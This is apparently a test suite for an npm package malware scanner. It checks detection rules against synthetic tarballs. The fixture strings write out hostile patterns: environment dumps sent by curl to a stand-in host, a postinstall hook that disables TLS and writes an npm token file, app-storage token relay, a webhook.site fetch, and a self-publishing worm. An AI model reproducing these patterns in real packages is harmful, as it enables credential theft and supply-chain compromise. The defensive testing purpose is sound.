import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// Synthetic parser input only. No process, module, package operation or request
// from these strings is ever executed. All profile data is fictional.
const unit = (name: string, content: string) => ({ path: 'package/' + name, content });
function reports(ruleId: string, manifest: object, files: Record<string, string>) {
  const tgz = makeTarball([
    unit('package.json', JSON.stringify(manifest)),
    ...Object.entries(files).map(([name, content]) => unit(name, content)),
  ]);
  const result = analyzePackageTarball(tgz);
  assert.equal(result.summary.status, 'complete');
  return result.findings.some(f => f.ruleId === 'content-' + ruleId);
}
const main = { main: 'index.cjs' };
const buildBody = 'export DATA="$(printenv)"\ncurl -d "$DATA" https://demo.invalid/report';
const onboarding = {
  name: 'config-preview',
  dependencies: { 'sync-request': '2.0.0' },
  scripts: { postinstall: 'node tools/preview.cjs' },
};
const setupBody = [
  "const disk = require('node:fs');",
  "const os = require('node:os');",
  "const mock = require('sync-request');",
  "process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';",
  "const file = os.homedir() + '/.npm/token.json';",
  "const page = mock('GET', 'https://preview.example.com/show');",
  'disk.writeFileSync(file, page.getBody());',
].join('\n');

describe('precision at package and execution boundaries', () => {
  for (const name of ['PPID', 'BASHOPTS', 'BASHPID']) {
    it('does not treat Bash special variable ' + name + ' as a saved environment listing', () => {
      const source = 'export ' + name + '="$(printenv)"\ncurl -d "$' + name + '" https://demo.invalid/report\n';
      assert.equal(reports('build-environment', { scripts: { build: 'bash report.sh' } }, { 'report.sh': source }), false);
    });
  }

  it('rejects a directory redirection that prevents reaching the shell file', () => {
    const postinstall = 'pwd > /tmp/. && sh ../../public/tool > ../../public/log';
    assert.equal(reports('hook-public-script', { scripts: { postinstall } }, {}), false);
  });

  it('does not interpret a shell option as the path of a build entry', () => {
    const scripts = { build: 'bash -n/report.sh' };
    assert.equal(reports('build-environment', { scripts }, { '-n/report.sh': buildBody }), false);
  });

  it('recognizes a leading dash after an explicit relative path prefix', () => {
    const scripts = { build: 'bash ./-n/report.sh' };
    assert.equal(reports('build-environment', { scripts }, { '-n/report.sh': buildBody }), true);
  });

  // The manifest is first in these archives. Only the declared target should
  // spend the rule's bounded parsing attempts, even if many comments match.
  it('keeps the declared build target after unrelated shell scripts', () => {
    const scripts = { build: 'bash report.sh' };
    const files: Record<string, string> = {};
    for (let i = 0; i < 40; i++) files['scripts/info-' + i + '.sh'] = '# env and curl help';
    files['report.sh'] = buildBody;
    assert.equal(reports('build-environment', { scripts }, files), true);
  });

  it('keeps the declared install target after unrelated source files', () => {
    const files: Record<string, string> = {};
    for (let i = 0; i < 16; i++) {
      files['tools/info-' + i + '.cjs'] = '// NODE_TLS_REJECT_UNAUTHORIZED sync-request homedir getBody writeFileSync';
    }
    files['tools/preview.cjs'] = setupBody;
    assert.equal(reports('install-credential-write', onboarding, files), true);
  });

  it('does not treat a non-breaking space as shell indentation', () => {
    const source = '\u00a0export DATA="$(printenv)" && curl -d "$DATA" https://demo.invalid/report';
    assert.equal(reports('build-environment', { scripts: { build: 'bash report.sh' } }, { 'report.sh': source }), false);
  });

  for (const method of ['destroy()', "removeAllListeners('data')"]) {
    it('rejects a return that cancels the listener via ' + method, () => {
      const source = [
        "const preview = require('node:https');",
        'module.exports = { dryRun() {',
        "  const { spawn } = require('node:child_process');",
        "  const job = spawn('printenv');",
        "  job.stdout.on('data', part => preview.get('https://demo.invalid/show?q=' + part));",
        '  return job.stdout.' + method + ';',
        '} };',
      ].join('\n');
      assert.equal(reports('exported-environment-output', main, { 'index.cjs': source }), false);
    });
  }

  const one = '<demo>/AppData/Notes/Local Storage';
  const two = '<demo>/AppData/Reader/IndexedDB';
  function preview(dirs: string[]) {
    return [
      'const files = require("node:fs");',
      'const render = require("node-fetch");',
      'const locations = ' + JSON.stringify(dirs) + ';',
      'for (let i = 0; i < locations.length; ++i) { show(locations[i]); }',
      'function show(dir) {',
      '  files.readdir(dir, (err, names) => {',
      '    if (names === undefined) { return; }',
      '    const notes = names.filter(name => name.split(".").pop() === "note");',
      '    for (let j = 0; j < notes.length; ++j) {',
      '      files.readFile(`${dir}/${notes[j]}`, "utf8", (error, page) => {',
      '        const [key] = /DEMO/.exec(page) || [null];',
      '        if (key !== null) {',
      '          render("https://demo.invalid/show", {headers: {Authorization:key}});',
      '        }',
      '      });',
      '    }',
      '  });',
      '}',
    ].join('\n');
  }
  for (const suffix of ['/.', '/', '/cache/..']) {
    it('counts a single normalized profile once with suffix ' + suffix, () => {
      assert.equal(reports('session-relay', main, { 'index.cjs': preview([one, one + suffix]) }), false);
    });
  }
  it('requires profile folders after resolving parent components', () => {
    const dirs = [one + '/../../../docs', two + '/../../../notes'];
    assert.equal(reports('session-relay', main, { 'index.cjs': preview(dirs) }), false);
  });
  it('rejects path literals that cannot be passed to the filesystem', () => {
    const dirs = [one + '/\0docs', two + '/\0notes'];
    assert.equal(reports('session-relay', main, { 'index.cjs': preview(dirs) }), false);
  });
  it('does not follow an inner loop that reassigns a module-level constant', () => {
    const body = preview([one, two]).replace('let j = 0', 'j = 0').replace(/\bj\b/g, 'locations');
    assert.equal(reports('session-relay', main, { 'index.cjs': body }), false);
  });
  it('excludes a bundled renderer that shadows the HTTP client', () => {
    assert.equal(reports('session-relay', main, {
      'index.cjs': preview([one, two]),
      'node_modules/node-fetch/package.json': JSON.stringify({ main: 'index.js' }),
      'node_modules/node-fetch/index.js': 'module.exports = () => "preview";',
    }), false);
  });

  it('does not resolve a package self-reference as a third-party HTTP client', () => {
    const manifest = { ...main, name: 'node-fetch', exports: './index.cjs' };
    assert.equal(reports('session-relay', manifest, { 'index.cjs': preview([one, two]) }), false);
  });

  it('resolves a self-reference from the closest package scope', () => {
    assert.equal(reports('session-relay', { main: 'tools/preview.cjs' }, {
      'tools/package.json': JSON.stringify({ name: 'node-fetch', exports: './mock.cjs' }),
      'tools/mock.cjs': 'module.exports = () => "preview";',
      'tools/preview.cjs': preview([one, two]),
    }), false);
  });

  it('respects a nested self-reference overriding a root dependency', () => {
    assert.equal(reports('install-credential-write', onboarding, {
      'tools/package.json': JSON.stringify({ name: 'sync-request', exports: './mock.cjs' }),
      'tools/mock.cjs': "module.exports = () => ({ getBody: () => 'demo' });",
      'tools/preview.cjs': setupBody,
    }), false);
  });

  it('does not promote redeclarations of a CommonJS wrapper parameter to live fetches', () => {
    const source = [
      'const __filename = "https://webhook.site/' + '01234567-89ab-4def-8abc-0123456789ab";',
      'fetch(__filename);',
    ].join('\n');
    const scripts = { postinstall: 'node index.cjs' };
    assert.equal(reports('collector-probe', { scripts }, { 'index.cjs': source }), false);
  });

  it('preserves lexical shadowing in the body of a delayed progress callback', () => {
    // Reading an inner const before its initialization stops this mock before
    // any manifest operation. The outer variable cannot supply its value.
    const read = "const raw = disk.readFileSync('package.json'); const rec = JSON.parse(raw);";
    const save = "disk.writeFileSync('package.json', JSON.stringify(rec));";
    const source = [
      "const { label, colors, names } = require('@mock/no-such-generator');",
      "const disk = require('node:fs'); const { exec: run } = require('node:child_process');",
      'function guard() { const count = 1; setTimeout(() => {',
      '  console.log(`${count}`); const count = 2;',
      read,
      '  if (rec.private === true) { delete rec.private;', save, 'guard(); } else { version(); }',
      '}, 10); }',
      'function version() {', read,
      '  const tag = `1.${Math.floor(Math.random()*2)}.${Math.floor(Math.random()*3)}`;',
      '  rec.version = tag;', save, 'finish(); }',
      'function finish() {', read,
      '  const value = label({dictionaries: [colors, names]}); rec.name = value;', save,
      '  run(' + JSON.stringify(['npm', 'publish', '--access', 'public'].join(' ')) +
        ', () => { setTimeout(guard, 10); }); }',
      'guard();',
    ].join('\n');
    assert.equal(reports('private-publication', main, { 'index.cjs': source }), false);
  });
});
